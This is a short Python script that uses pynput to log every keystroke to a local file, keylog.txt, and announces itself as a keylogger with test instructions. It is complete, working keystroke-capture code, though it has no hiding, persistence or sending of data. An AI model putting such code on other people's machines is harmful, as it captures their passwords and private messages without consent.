from pynput.keyboard import Listener
# This function runs every time a key is pressed
def log_keystroke(key):
    key = str(key).replace("'", "")   # Clean format (remove quotes)
    if key == "Key.space":
        key = " [SPACE] "
    elif key == "Key.enter":
        key = " [ENTER]\n"
    elif key == "Key.backspace":
        key = " [BACKSPACE] "
    elif key.startswith("Key."):
        key = f" [{key.upper()}] "  # e.g., [SHIFT], [CTRL]
    with open("keylog.txt", "a") as file:
        file.write(key)
print("Keylogger started... (press keys to test)")
print("Press CTRL + C in terminal to stop.")
with Listener(on_press=log_keystroke) as listener:
    listener.join()
